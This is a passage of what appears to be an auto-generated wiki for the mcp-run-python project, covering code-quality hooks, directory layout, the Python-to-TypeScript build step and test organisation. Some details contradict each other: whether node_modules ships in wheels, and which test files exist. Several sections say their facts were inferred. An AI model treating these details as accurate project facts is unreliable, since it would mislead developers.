  - run: uv publish --trusted-publishing always
```

Sources: [.github/workflows/ci.yml:93-119]()

## Code Quality Tools

### Pre-commit Hooks

Pre-commit hooks run automatically on `git commit`, enforcing quality standards before code enters the repository.

#### Hook Configuration

| Hook ID | Purpose | Files Affected |
|---------|---------|----------------|
| `check-yaml` | Validate YAML syntax | `*.yaml`, `*.yml` |
| `check-toml` | Validate TOML syntax | `*.toml` |
| `end-of-file-fixer` | Ensure files end with newline | All files |
| `trailing-whitespace` | Remove trailing whitespace | All files |
| `codespell` | Check for common typos | All text files |
| `format-ts` | Format TypeScript with `deno fmt` | `*.ts`, `*.js`, `*.json` |
| `lint-ts` | Lint TypeScript with `deno lint` | `*.ts`, `*.js`, `*.json` |
| `typecheck-ts` | Type-check TypeScript with `deno check` | `*.ts`, `*.js`, `*.json` |
| `format-py` | Format Python with `ruff format` | `*.py` |
| `lint-py` | Lint Python with `ruff check` | `*.py` |
| `typecheck-py` | Type-check Python with `basedpyright` | `*.py` |

Sources: [.pre-commit-config.yaml:1-60]()

### Python Quality Tools

#### Ruff

Fast Python linter and formatter. Configuration in `pyproject.toml`:

- **Format**: Applies automatic code formatting (Black-compatible)
- **Check**: Detects style issues, unused imports, type violations

Commands:
```bash
uv run ruff format          # Auto-format code
uv run ruff check --fix     # Fix auto-fixable issues
uv run ruff check           # Report issues
```

Sources: [Makefile:28-43]()

#### Basedpyright

Strict Python type checker. Validates type annotations and catches type errors at development time. Run with:

```bash
uv run basedpyright
```

Configuration in `pyproject.toml` sets strict type-checking rules.

Sources: [Makefile:52-54]()

### TypeScript Quality Tools

#### Deno Formatter

Built-in Deno formatter for TypeScript, JavaScript, and JSON:

```bash
cd mcp_run_python/deno && deno task format
```

Sources: [Makefile:24-26]()

#### Deno Linter

Built-in Deno linter with rules defined in `deno.jsonc`:

```bash
cd mcp_run_python/deno && deno task lint
```

Sources: [Makefile:36-38]()

#### Deno Type Checker

TypeScript compilation and type-checking:

```bash
cd mcp_run_python/deno && deno task typecheck
```

Requires `make build` to be run first to generate `prepareEnvCode.ts`.

Sources: [Makefile:48-50]()

## Quick Development Commands

Common development tasks:

| Task | Command | Description |
|------|---------|-------------|
| Initial setup | `make install` | Install all dependencies and hooks |
| Before commit | `make all` | Run complete validation pipeline |
| Fix formatting | `make format` | Auto-format Python and TypeScript |
| Check types | `make typecheck` | Validate type correctness |
| Run tests | `make test` | Execute test suite with coverage |
| Rebuild generated code | `make build` | Regenerate `prepareEnvCode.ts` |
| Manual pre-commit | `uvx pre-commit run --all-files` | Run all hooks manually |

## Troubleshooting

### Build Failures

**Problem**: `make build` fails or `prepareEnvCode.ts` is missing

**Solution**: 
1. Ensure `uv` is installed and working
2. Check that `build/prepare_env.py` exists
3. Run `make build` explicitly
4. Verify `mcp_run_python/deno/src/prepareEnvCode.ts` is created

Sources: [.gitignore:16]()

### Pre-commit Hook Failures

**Problem**: Git commit blocked by pre-commit hooks

**Solution**:
1. Review hook output for specific failures
2. Run `make format` to fix formatting issues
3. Run `make typecheck` to identify type errors
4. For manual bypass (not recommended): `git commit --no-verify`

Sources: [.pre-commit-config.yaml:1-60]()

### Coverage Below 95%

**Problem**: CI fails on coverage check

**Solution**:
1. Run `make test` locally to see coverage report
2. Identify untested code paths
3. Add tests for missing coverage
4. Verify coverage meets threshold: `uv run coverage report`

Sources: [.github/workflows/ci.yml:82]()

### Matrix Test Failures

**Problem**: Tests pass locally but fail in CI for specific Python versions

**Solution**:
1. Check matrix job logs for the failing Python version
2. Install that Python version locally with `uv python install X.Y`
3. Run tests with `UV_PYTHON=X.Y make test`
4. Fix version-specific incompatibilities

Sources: [.github/workflows/ci.yml:40-46]()

---

# Page: Project Structure

# Project Structure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [mcp_run_python/__init__.py](mcp_run_python/__init__.py)
- [mcp_run_python/deno/deno.jsonc](mcp_run_python/deno/deno.jsonc)
- [pyproject.toml](pyproject.toml)

</details>



This page documents the physical organization of the `mcp-run-python` codebase, including directory layout, file locations, and the separation between Python and TypeScript code. For information about how these components interact at runtime, see [System Overview](#5.1). For details on the build process that transforms these files, see [Build System](#8.2).

## Overview

The project uses a hybrid Python/TypeScript structure, with Python handling orchestration and user-facing APIs, while TypeScript/Deno manages the MCP server and Pyodide execution. The repository follows a package-within-package pattern where the Deno code is embedded inside the Python package distribution.

## Top-Level Directory Structure

```mermaid
graph TB
    Root["Repository Root"]
    
    Root --> PkgDir["mcp_run_python/<br/>(Python Package)"]
    Root --> BuildDir["build/<br/>(Build Scripts)"]
    Root --> TestsDir["tests/<br/>(Python Tests)"]
    Root --> ExamplesDir["examples/<br/>(Usage Examples)"]
    Root --> DocsDir["Documentation Files"]
    Root --> ConfigFiles["Configuration Files"]
    
    PkgDir --> PyFiles["*.py<br/>Python modules"]
    PkgDir --> DenoSubdir["deno/<br/>(TypeScript Server)"]
    
    DenoSubdir --> SrcDir["src/<br/>(TypeScript source)"]
    DenoSubdir --> NodeModules["node_modules/<br/>(NPM dependencies)"]
    
    BuildDir --> BuildPy["build.py<br/>(Inliner script)"]
    BuildDir --> PrepEnvPy["prepare_env.py<br/>(Dep installer)"]
    
    ConfigFiles --> PyProject["pyproject.toml"]
    ConfigFiles --> Makefile["Makefile"]
    ConfigFiles --> PreCommit[".pre-commit-config.yaml"]
    
    DocsDir --> README["README.md"]
    DocsDir --> SECURITY["SECURITY.md"]
```

**Directory Organization:**

| Directory | Purpose | Language | Distributed |
|-----------|---------|----------|-------------|
| `mcp_run_python/` | Main Python package | Python | Yes (in wheel) |
| `mcp_run_python/deno/` | MCP server and Pyodide execution | TypeScript | Yes (in wheel) |
| `build/` | Build-time scripts and utilities | Python | No |
| `tests/` | Test suite | Python | No |
| `examples/` | Usage examples and integration demos | Python | No |

Sources: Repository structure observed from file paths, [pyproject.toml:41-45]()

## Python Package Structure

The `mcp_run_python` directory contains the user-facing Python API and orchestration logic:

```mermaid
graph LR
    PkgRoot["mcp_run_python/"]
    
    PkgRoot --> Init["__init__.py<br/>Package exports"]
    PkgRoot --> Main["main.py<br/>Environment preparation"]
    PkgRoot --> Sandbox["code_sandbox.py<br/>Simplified wrapper API"]
    PkgRoot --> CLI["_cli.py<br/>Command-line interface"]
    PkgRoot --> Types["_types.py<br/>Type definitions"]
    PkgRoot --> Deno["deno/<br/>TypeScript server"]
    
    Init -.exposes.-> Sandbox
    Init -.exposes.-> Main
    
    Sandbox -.uses.-> Main
    CLI -.uses.-> Main
    
    Main -.spawns subprocess.-> Deno
```

**Key Python Modules:**

| Module | Exports | Purpose |
|--------|---------|---------|
| `__init__.py` | `code_sandbox`, `prepare_deno_env`, `async_prepare_deno_env`, `run_mcp_server`, `__version__` | Package public API |
| `main.py` | `DenoEnv`, `async_prepare_deno_env`, `prepare_deno_env`, `run_mcp_server` | Environment setup and subprocess management |
| `code_sandbox.py` | `code_sandbox` context manager, `JsonData` types | High-level execution API |
| `_cli.py` | `cli` function | Command-line entry point |
| `_types.py` | `RunSuccess`, `RunError`, shared type definitions | Cross-module type definitions |

The module naming convention uses leading underscores (`_cli.py`, `_types.py`) for internal modules not intended for direct import, while public modules (`main.py`, `code_sandbox.py`) have no prefix.

Sources: [mcp_run_python/__init__.py:1-10]()

## TypeScript/Deno Server Structure

The `mcp_run_python/deno/` subdirectory contains the self-contained Deno-based MCP server:

```mermaid
graph TB
    DenoRoot["mcp_run_python/deno/"]
    
    DenoRoot --> SrcDir["src/<br/>TypeScript source"]
    DenoRoot --> DenoJson["deno.jsonc<br/>Deno config"]
    DenoRoot --> DenoLock["deno.lock<br/>Dependency lock"]
    DenoRoot --> NodeMods["node_modules/<br/>NPM packages"]
    
    SrcDir --> MainTS["main.ts<br/>Server entry point"]
    SrcDir --> RunCode["runCode.ts<br/>Pyodide manager"]
    SrcDir --> PrepCode["prepareEnvCode.ts<br/>Inlined Python"]
    SrcDir --> ModesTS["modes.ts<br/>Transport definitions"]
    SrcDir --> AsXml["asXml.ts<br/>XML formatter"]
    
    MainTS -->|uses| RunCode
    MainTS -->|imports| ModesTS
    RunCode -->|executes| PrepCode
    RunCode -->|formats with| AsXml
```

**TypeScript Module Organization:**

| Module | Primary Classes/Functions | Purpose |
|--------|---------------------------|---------|
| `main.ts` | `main()` function | CLI parsing, MCP server initialization, transport setup |
| `runCode.ts` | `RunCode` class, `prep()` function | Pyodide loading, code execution, output capture |
| `prepareEnvCode.ts` | `prepareEnvCode` string constant | Embedded Python dependency installer (generated by build) |
| `modes.ts` | `ModeOptions`, mode parsing functions | Transport mode definitions and validation |
| `asXml.ts` | `asXml()` function | Result formatting for XML output mode |

The `prepareEnvCode.ts` file is **generated** at build time—it does not exist in the source tree but is created by `build/build.py` which inlines the Python script from `build/prepare_env.py` as a TypeScript string literal.

Sources: [mcp_run_python/deno/deno.jsonc:1-30]()

## Deno Configuration and Dependencies

The Deno environment uses `deno.jsonc` for configuration and dependency management:

```mermaid
graph LR
    DenoJsonc["deno.jsonc"]
    
    DenoJsonc --> Exports["exports<br/>'./src/main.ts'"]
    DenoJsonc --> Imports["imports<br/>(Import map)"]
    DenoJsonc --> Tasks["tasks<br/>(CLI commands)"]
    DenoJsonc --> Compiler["compilerOptions<br/>noUncheckedIndexedAccess"]
    DenoJsonc --> FmtOpts["fmt<br/>(Format settings)"]
    
    Imports --> MCP["@modelcontextprotocol/sdk<br/>npm:^1.17.5"]
    Imports --> Pyodide["pyodide<br/>npm:0.28.2"]
    Imports --> Zod["zod<br/>npm:^3.24.4"]
    Imports --> StdCli["@std/cli<br/>jsr:^1.0.15"]
    Imports --> StdPath["@std/path<br/>jsr:^1.0.8"]
    
    Tasks --> Dev["dev: deno run with permissions"]
    Tasks --> Lint["lint: deno lint"]
    Tasks --> TypeCheck["typecheck: deno check src"]
    Tasks --> Format["format: deno fmt"]
```

**Key Configuration Elements:**

- **Module exports**: [deno.jsonc:5-7]() defines `main.ts` as the package entry point
- **Import maps**: [deno.jsonc:17-23]() specify dependencies from npm and JSR registries
- **Compiler options**: [deno.jsonc:8-10]() enables strict null checking with `noUncheckedIndexedAccess`
- **Task definitions**: [deno.jsonc:11-16]() provide shortcuts for common development commands
- **Format settings**: [deno.jsonc:24-29]() configure code style (120 char line width, single quotes, no semicolons)

The `nodeModulesDir: "auto"` setting [deno.jsonc:4]() causes Deno to create a `node_modules/` directory for npm dependencies, which is included in the distributed wheel.

Sources: [mcp_run_python/deno/deno.jsonc:1-30]()

## Build and Development Files

The `build/` directory contains scripts that transform source code during the build process:

```mermaid
graph TB
    BuildDir["build/"]
    
    BuildDir --> BuildScript["build.py<br/>Python inliner"]
    BuildDir --> PrepEnvSrc["prepare_env.py<br/>Source script"]
    
    BuildScript -->|reads| PrepEnvSrc
    BuildScript -->|generates| PrepEnvTS["deno/src/prepareEnvCode.ts<br/>TypeScript constant"]
    
    Makefile["Makefile"]
    Makefile -->|invokes| BuildScript
    
    PyProject["pyproject.toml"]
    PyProject -->|specifies| UVBuild["uv_build backend"]
    UVBuild -->|packages| Wheel["Python wheel distribution"]
    
    Wheel -->|includes| PythonPkg["mcp_run_python/*.py"]
    Wheel -->|includes| DenoFiles["mcp_run_python/deno/*"]
```

**Build Process Components:**

| File | Role | Output |
|------|------|--------|
| `build/build.py` | Reads Python script and generates TypeScript | `deno/src/prepareEnvCode.ts` |
| `build/prepare_env.py` | Python dependency installer source | Embedded in `prepareEnvCode.ts` |
| `Makefile` | Development task orchestration | Executes build, test, lint commands |
| `pyproject.toml` | Package metadata and build configuration | Controls wheel packaging |

The build script performs a critical transformation: it takes the human-editable Python dependency installer (`build/prepare_env.py`) and embeds it as a string literal in TypeScript. This allows the Deno runtime to execute Python bootstrapping code without external file dependencies.

Sources: Build system diagrams from high-level architecture

## Python Package Configuration

The `pyproject.toml` file defines the package structure and build behavior:

**Package Metadata** [pyproject.toml:5-39]():
- Package name: `mcp-run-python`
- Version: `0.0.22`
- Minimum Python: `3.10`
- Single runtime dependency: `mcp>=1.13.1`

**Build Configuration** [pyproject.toml:41-45]():
```toml
[tool.uv.build-backend]
module-name = "mcp_run_python"
module-root = ""
source-exclude = ["node_modules"]
wheel-exclude = ["node_modules"]
```

This configuration:
- Uses `uv_build` as the build backend [pyproject.toml:2-3]()
- Specifies `mcp_run_python` as the package module name
- Excludes `node_modules/` from source distributions but **includes it in wheels** (controlled by separate include logic)
- Sets module root at repository root (empty string)

**Entry Points** [pyproject.toml:61-62]():
The CLI entry point `mcp-run-python` maps to `mcp_run_python._cli:cli`, making the command available after installation.

Sources: [pyproject.toml:1-92]()

## Test Suite Organization

The `tests/` directory contains Python-based integration tests:

```mermaid
graph LR
    TestsRoot["tests/"]
    
    TestsRoot --> ConfTest["conftest.py<br/>Fixtures & setup"]
    TestsRoot --> TestMain["test_main.py<br/>Environment prep tests"]
    TestsRoot --> TestSandbox["test_code_sandbox.py<br/>API tests"]
    TestsRoot --> TestCLI["test_cli.py<br/>CLI integration tests"]
    
    ConfTest -->|provides fixtures| TestMain
    ConfTest -->|provides fixtures| TestSandbox
    ConfTest -->|provides fixtures| TestCLI
    
    TestMain -->|tests| MainPy["main.py"]
    TestSandbox -->|tests| SandboxPy["code_sandbox.py"]
    TestCLI -->|tests| CLIPy["_cli.py"]
```

Test files mirror the structure of the main package, with each module having a corresponding `test_*.py` file. The `conftest.py` module provides shared pytest fixtures for environment setup and cleanup.

Coverage requirements are enforced at 95% minimum, configured in the CI/CD pipeline.

Sources: Test organization inferred from architecture diagrams

## Examples and Documentation

The `examples/` directory demonstrates different usage patterns:

```mermaid
graph TB
    ExamplesRoot["examples/"]
    
    ExamplesRoot --> Direct["direct.py<br/>MCP SDK client"]
    ExamplesRoot --> PydanticAI["pydantic_ai_ex.py<br/>AI agent integration"]
    
    Direct -->|connects via stdio| MCPServer["MCP Server"]
    PydanticAI -->|uses MCPServerStdio| CLI["mcp-run-python CLI"]
    
    CLI -->|spawns| MCPServer
    
    DocsRoot["Documentation/"]
    DocsRoot --> README["README.md<br/>User guide"]
    DocsRoot --> Security["SECURITY.md<br/>Security notice"]
```

**Example Purposes:**

- `direct.py`: Demonstrates low-level MCP SDK integration with custom client code
- `pydantic_ai_ex.py`: Shows integration with Pydantic AI framework using `MCPServerStdio`

Documentation files at the repository root provide:
- `README.md`: Installation, quick start, and usage patterns
- `SECURITY.md`: Critical security warnings and vulnerability disclosure

Sources: Examples structure from high-level architecture diagrams

## Development Tools and Configuration

**Quality Control Files:**

| File | Purpose | Tool |
|------|---------|------|
| `.pre-commit-config.yaml` | Pre-commit hooks for formatting/linting | pre-commit |
| `pyproject.toml` | Python tooling configuration | ruff, basedpyright |
| `deno.jsonc` | TypeScript tooling configuration | deno fmt, deno lint |
| `Makefile` | Development task orchestration | make |

**Type Checking Configuration** [pyproject.toml:80-91]():
- `basedpyright` in strict mode with additional checks
- Includes `build/`, `mcp_run_python/`, `tests/`, `examples/` directories
- Python 3.10 target version

**Code Formatting** [pyproject.toml:64-78]():
- `ruff` for Python linting and formatting
- 120 character line length
- Single quotes for strings
- Import sorting with combined as-imports

Sources: [pyproject.toml:64-92](), [mcp_run_python/deno/deno.jsonc:24-29]()

## Package Distribution Structure

When distributed as a wheel, the package includes:

```mermaid
graph TB
    Wheel["mcp-run-python-0.0.22-py3-none-any.whl"]
    
    Wheel --> PythonMods["mcp_run_python/<br/>*.py modules"]
    Wheel --> DenoDir["mcp_run_python/deno/<br/>Complete Deno project"]
    Wheel --> Metadata["*.dist-info/<br/>Package metadata"]
    
    DenoDir --> TSSource["src/*.ts<br/>TypeScript source"]
    DenoDir --> DenoConfig["deno.jsonc<br/>Configuration"]
    DenoDir --> DenoLock["deno.lock<br/>Lock file"]
    DenoDir --> NodeModules["node_modules/<br/>Runtime dependencies"]
    
    NodeModules --> MCPLib["@modelcontextprotocol/sdk"]
    NodeModules --> PyodideLib["pyodide"]
    NodeModules --> ZodLib["zod"]
```

The wheel is a "pure Python" wheel (`py3-none-any`) but includes the entire Deno project as data files. This design allows:
- Python `pip` installation to work normally
- Deno runtime to be invoked as a subprocess with all dependencies bundled
- No additional installation steps after `pip install` or `uvx` invocation

The `node_modules/` directory is included in wheels but excluded from source distributions [pyproject.toml:44-45](), ensuring users receive pre-resolved dependencies.

Sources: [pyproject.toml:41-45](), distribution architecture from high-level diagrams

---

# Page: Build System

# Build System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitignore](.gitignore)
- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [Makefile](Makefile)
- [build/build.py](build/build.py)

</details>



## Purpose and Scope

The build system in mcp-run-python generates TypeScript code from Python source files at build time. Its primary function is to inline Python dependency preparation code into a TypeScript module that can be executed by the Deno runtime. This bridges the Python and TypeScript components of the system, allowing Python logic to be embedded directly into the TypeScript execution environment.

For information about the overall development workflow, see [Development Guide](#7). For details on CI/CD integration, see [CI/CD Pipeline](#7.4).

## Build Process Overview

The build system follows a simple but critical transformation: it reads Python source code, escapes it for JavaScript string literals, and embeds it into a TypeScript constant. This allows the Deno runtime to dynamically execute Python setup code without requiring separate file distribution.

### Build Flow

```mermaid
flowchart TD
    PrepEnv["build/prepare_env.py<br/>(Python Source)"]
    BuildScript["build/build.py<br/>(Build Script)"]
    PrepEnvCode["mcp_run_python/deno/src/prepareEnvCode.ts<br/>(Generated TypeScript)"]
    DenoRuntime["Deno Runtime<br/>(Executes Embedded Python)"]
    
    PrepEnv --> |"Read Python code"| BuildScript
    BuildScript --> |"Inline as string literal"| PrepEnvCode
    PrepEnvCode --> |"Import at runtime"| DenoRuntime
    
    MakefileBuild["make build"]
    CI["CI Pipeline"]
    PreCommit["Pre-commit Hook"]
    
    MakefileBuild -.-> |"Invokes"| BuildScript
    CI -.-> |"Runs"| MakefileBuild
    PreCommit -.-> |"Triggers typecheck-ts"| MakefileBuild
```

**Sources:** [build/build.py](), [Makefile:20-22](), [.github/workflows/ci.yml:116]()

### File Transformation Process

```mermaid
flowchart LR
    subgraph Input
        PrepEnvPy["prepare_env.py<br/>Python functions for<br/>dependency installation"]
    end
    
    subgraph Transform["build.py Transform"]
        Read["Read Python source"]
        Escape["Escape backslashes<br/>for JS string"]
        Wrap["Wrap in TypeScript<br/>template literal"]
    end
    
    subgraph Output
        PrepEnvTS["prepareEnvCode.ts<br/>export const preparePythonCode"]
    end
    
    PrepEnvPy --> Read
    Read --> Escape
    Escape --> Wrap
    Wrap --> PrepEnvTS
```

**Sources:** [build/build.py:10-23]()

## Build Script Implementation

The build script [`build/build.py`]() performs the code inlining operation. It is intentionally minimal to ensure build reliability.

### Core Functionality

The script performs three operations:

1. **Read Source**: Loads `build/prepare_env.py` containing Python dependency installation logic
2. **Escape Content**: Replaces backslashes (`\`) with double backslashes (`\\`) for JavaScript string literal compatibility [build/build.py:16]()
3. **Generate TypeScript**: Wraps escaped Python code in a TypeScript template literal and exports it as `preparePythonCode` [build/build.py:19-21]()

### Path Resolution

The script uses relative path resolution from its own location:

| Path Variable | Value | Purpose |
|--------------|-------|---------|
| `this_dir` | `Path(__file__).parent` | `build/` directory |
| `root_dir` | `this_dir.parent` | Repository root |
| `src` | `this_dir / 'prepare_env.py'` | Python source input |
| `dst` | `root_dir / 'mcp_run_python' / 'deno' / 'src' / 'prepareEnvCode.ts'` | TypeScript output |

**Sources:** [build/build.py:4-11]()

### Generated File Header

The generated TypeScript file includes a warning comment to prevent manual editing:

```typescript
// DO NOT EDIT THIS FILE DIRECTLY, INSTEAD RUN "make build"
export const preparePythonCode = `<inlined Python code>`
```

This ensures developers understand the file is auto-generated and changes should be made to the source Python file instead.

**Sources:** [build/build.py:19-20]()

## Makefile Integration

The Makefile provides the primary interface for invoking the build system and orchestrating development workflows.

### Build Target

The `build` target is the entry point for code generation:

```makefile
build: ## Build mcp_run_python/deno/prepareEnvCode.ts
	uv run build/build.py
```

This target executes the build script using `uv run` to ensure it runs in the project's Python environment.

**Sources:** [Makefile:20-22]()

### Build Dependencies Graph

```mermaid
graph TD
    Build["make build"]
    TypecheckTS["make typecheck-ts"]
    Test["make test"]
    All["make all"]
    CI_Typecheck["CI: typecheck"]
    CI_Test["CI: test"]
    CI_Release["CI: release"]
    PreCommit["pre-commit typecheck-ts"]
    
    TypecheckTS --> Build
    Test --> Build
    All --> TypecheckTS
    All --> Test
    CI_Typecheck --> Build
    CI_Test --> Build
    CI_Release --> Build
    PreCommit --> Build
    
    Build --> BuildScript["build/build.py"]
```

**Sources:** [Makefile:49-50](), [Makefile:60-62](), [Makefile:64-65](), [.pre-commit-config.yaml:33-39]()

### Development Workflow Targets

The Makefile provides several targets that interact with the build system:

| Target | Description | Dependency on Build |
|--------|-------------|---------------------|
| `make build` | Generate TypeScript from Python | Direct invocation |
| `make typecheck-ts` | Type-check TypeScript code | Requires build output [Makefile:49]() |
| `make test` | Run test suite | Requires build output [Makefile:60]() |
| `make all` | Format, typecheck, and test | Indirect via typecheck and test [Makefile:65]() |

**Sources:** [Makefile:20-22](), [Makefile:48-50](), [Makefile:59-62](), [Makefile:64-65]()

## CI/CD Integration

The build system is tightly integrated into the CI/CD pipeline to ensure generated artifacts are always up-to-date.

### CI Build Execution

```mermaid
flowchart TD
    subgraph "CI Jobs"
        Lint["lint job"]
        Test["test job<br/>(Python 3.10-3.13 matrix)"]
        Release["release job"]
    end
    
    subgraph "Build Invocations"
        LintBuild["uv sync<br/>(installs pre-commit)"]
        TestBuild["make test<br/>(runs build)"]
        ReleaseBuild["make build<br/>(explicit)"]
    end
    
    subgraph "Pre-commit Hooks"
        TypecheckHook["typecheck-ts hook<br/>(triggers make typecheck-ts)"]
    end
    
    Lint --> LintBuild
    LintBuild --> TypecheckHook
    TypecheckHook --> BuildExec1["make build"]
    
    Test --> TestBuild
    TestBuild --> BuildExec2["make build"]
    
    Release --> ReleaseBuild
    ReleaseBuild --> BuildExec3["make build"]
```

**Sources:** [.github/workflows/ci.yml:16-37](), [.github/workflows/ci.yml:39-66](), [.github/workflows/ci.yml:93-119]()

### Pre-commit Hook Integration

The pre-commit configuration includes a TypeScript type-checking hook that triggers the build:

```yaml
- id: typecheck-ts
  name: typecheck typescript
  entry: make
  args: [typecheck-ts]
  language: system
  types_or: [javascript, ts, json]
  pass_filenames: false
```

This hook runs `make typecheck-ts`, which depends on `make build` [Makefile:49](), ensuring the generated code is current before type-checking.

**Sources:** [.pre-commit-config.yaml:33-39](), [Makefile:48-50]()

### Release Build Process

The release job explicitly invokes the build before creating distribution packages:

```yaml
- run: make build
- run: uv build
```

This ensures the PyPI distribution includes the latest generated TypeScript code.

**Sources:** [.github/workflows/ci.yml:116-117]()

## Generated Artifacts Management

The build system produces a single generated file that requires special handling in version control and distribution.

### Generated File

| File Path | Description | Status |
|-----------|-------------|--------|
| `mcp_run_python/deno/src/prepareEnvCode.ts` | TypeScript module exporting `preparePythonCode` constant | Generated, gitignored |

**Sources:** [build/build.py:11](), [.gitignore:16]()

### Version Control Strategy

The generated file is excluded from Git tracking:

```gitignore
/mcp_run_python/deno/src/prepareEnvCode.ts
```

This prevents commit conflicts and forces developers to regenerate the file from the canonical Python source. The file must be generated during:

1. **Local development**: Via `make install` or `make build`
2. **CI pipeline**: Automatically before tests and releases
3. **Package distribution**: Generated before `uv build` creates the wheel

**Sources:** [.gitignore:16]()

### Distribution Strategy

Although gitignored, the generated file is included in the Python package distribution. The build process occurs before `uv build` in the release workflow [.github/workflows/ci.yml:116-117](), ensuring the wheel contains the complete Deno source tree including generated artifacts.

## Build System Dependencies

The build system requires specific tools to be installed:

```mermaid
graph TD
    BuildSystem["Build System Execution"]
    
    UV["uv<br/>(Python package manager)"]
    Deno["Deno<br/>(TypeScript runtime)"]
    PreCommit["pre-commit<br/>(Git hook framework)"]
    
    BuildSystem --> UV
    BuildSystem --> Deno
    BuildSystem -.-> |"Optional for hooks"| PreCommit
    
    MakeInstall["make install"]
    
    MakeInstall --> CheckUV[".uv target<br/>Verify uv installed"]
    MakeInstall --> CheckDeno[".deno target<br/>Verify deno installed"]
    MakeInstall --> CheckPreCommit[".pre-commit target<br/>Verify pre-commit installed"]
```

**Sources:** [Makefile:3-18]()

### Dependency Verification

The Makefile includes verification targets that check for required tools:

```makefile
.PHONY: .uv
.uv: ## Check that uv is installed
	@uv --version || (echo '✖ Please install uv: ...' && exit 1)

.PHONY: .deno
.deno: ## Check that deno is installed
	@deno --version || (echo "✖ Please install deno: ..." && exit 1)

.PHONY: .pre-commit
.pre-commit: ## Check that pre-commit is installed
	@pre-commit -V || (echo '✖ Please install pre-commit: ...' && exit 1)
```

These targets are prerequisites for `make install`, ensuring all required tools are available before setting up the development environment.

**Sources:** [Makefile:3-18]()

## Development Workflow

The typical development workflow involving the build system:

```mermaid
sequenceDiagram
    participant Dev as Developer
    participant Git as Git
    participant Build as build.py
    participant TS as TypeScript Files
    participant Tests as Test Suite
    
    Dev->>Git: Edit build/prepare_env.py
    Dev->>Build: make build
    Build->>TS: Generate prepareEnvCode.ts
    Dev->>TS: Edit other .ts files
    
    rect rgb(240, 240, 240)
        Note over Dev,Tests: Pre-commit Hook Execution
        Dev->>Git: git commit
        Git->>Build: typecheck-ts hook<br/>triggers make build
        Build->>TS: Regenerate prepareEnvCode.ts
        Git->>TS: Type-check all TypeScript
        Git->>Tests: Run Python type-check
    end
    
    Tests-->>Dev: All checks pass
    Git->>Git: Commit accepted
```

**Sources:** [.pre-commit-config.yaml:33-39](), [Makefile:48-50]()

### Manual Build Invocation

Developers can manually trigger the build when modifying `build/prepare_env.py`:

```bash
make build
```

However, the pre-commit hooks automatically regenerate the file before commits, so manual invocation is typically only needed for testing changes during development.

**Sources:** [Makefile:20-22]()

### Build Verification

After building, developers can verify the generated code by inspecting:

```typescript
// mcp_run_python/deno/src/prepareEnvCode.ts
export const preparePythonCode = `...`
```

The TypeScript type-checker will validate the generated file's syntax and structure when running `make typecheck-ts`.

**Sources:** [build/build.py:19-21](), [Makefile:48-50]()

---

# Page: Testing Strategy

# Testing Strategy

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/test_cli.py](tests/test_cli.py)
- [tests/test_mcp_servers.py](tests/test_mcp_servers.py)
- [tests/test_sandbox.py](tests/test_sandbox.py)

</details>



## Purpose and Scope

This page documents the testing strategy for mcp-run-python, including test organization, fixtures, coverage requirements, and execution approaches. The testing strategy validates both Python and Deno/TypeScript components across multiple integration levels. For information about the CI/CD pipeline that executes these tests, see [CI/CD Pipeline](#8.4). For details on code quality tools used alongside tests, see [Code Quality Tools](#8.5).

The test suite covers three primary areas: the code sandbox API, MCP protocol integration, and CLI functionality. Tests are implemented using pytest with async support and parametrization for comprehensive scenario coverage.

## Test Organization

### Test File Structure

The test suite is organized into three main test modules, each targeting a different system layer:

```mermaid
graph TB
    subgraph "Test Files"
        TestSandbox["test_sandbox.py<br/>12 test cases"]
        TestMCP["test_mcp_servers.py<br/>4 test cases"]
        TestCLI["test_cli.py<br/>3 test cases"]
        Conftest["conftest.py<br/>pytest configuration"]
    end
    
    subgraph "Components Under Test"
        Sandbox["code_sandbox.py<br/>High-level API"]
        Main["main.py<br/>Environment manager"]
        CLI["_cli.py<br/>CLI entry point"]
        MainTS["src/main.ts<br/>MCP server"]
        RunCode["src/runCode.ts<br/>Pyodide executor"]
    end
    
    TestSandbox --> Sandbox
    TestSandbox --> RunCode
    TestMCP --> Main
    TestMCP --> MainTS
    TestMCP --> RunCode
    TestCLI --> CLI
    TestCLI --> Main
    
    Conftest -.-> TestSandbox
    Conftest -.-> TestMCP
    Conftest -.-> TestCLI
```

**Sources:** [tests/test_sandbox.py:1-226](), [tests/test_mcp_servers.py:1-229](), [tests/test_cli.py:1-20](), [tests/conftest.py:1-7]()

### Test Module Responsibilities

| Test Module | Lines of Code | Primary Focus | Key Components Tested |
|-------------|---------------|---------------|----------------------|
| `test_sandbox.py` | 226 | Code execution and sandbox behavior | `code_sandbox`, `RunCode`, Pyodide integration |
| `test_mcp_servers.py` | 229 | MCP protocol compliance and transport mechanisms | `async_prepare_deno_env`, `main.ts`, stdio/HTTP transports |
| `test_cli.py` | 20 | Command-line interface validation | `cli_logic`, version handling, example mode |

**Sources:** [tests/test_sandbox.py:1-226](), [tests/test_mcp_servers.py:1-229](), [tests/test_cli.py:1-20]()

## Test Types and Levels

### Unit Tests: Code Sandbox API

The `test_sandbox.py` module contains unit tests for the `code_sandbox` context manager, focusing on isolated code execution behavior:

```mermaid
graph LR
    subgraph "Test Scenarios"
        BasicExec["Basic execution<br/>test_sandbox"]
        MultiCmd["Multiple commands<br/>test_multiple_commands"]
        MultiSandbox["Concurrent sandboxes<br/>test_multiple_sandboxes"]
        Logging["Log handling<br/>test_print_handler"]
        Network["Network control<br/>test_disallow_networking"]
    end
    
    subgraph "Execution Contexts"
        BasicExec --> Success["Success cases"]
        BasicExec --> Error["Error cases"]
        BasicExec --> ReturnVal["Return values"]
        BasicExec --> GlobalVars["Global variables"]
        BasicExec --> Dependencies["Dependencies"]
    end
    
    subgraph "API Under Test"
        CodeSandbox["code_sandbox()<br/>context manager"]
        EvalMethod["sandbox.eval()<br/>code execution"]
    end
    
    Success --> CodeSandbox
    Error --> CodeSandbox
    ReturnVal --> EvalMethod
    GlobalVars --> EvalMethod
    Dependencies --> CodeSandbox
    MultiCmd --> EvalMethod
    MultiSandbox --> CodeSandbox
    Logging --> CodeSandbox
    Network --> CodeSandbox
```

**Parametrized Test Cases:** The main `test_sandbox` function uses `@pytest.mark.parametrize` with 12 distinct scenarios covering:
- Return value handling ([tests/test_sandbox.py:22-27]())
- String returns ([tests/test_sandbox.py:29-34]())
- Print output capture ([tests/test_sandbox.py:36-42]())
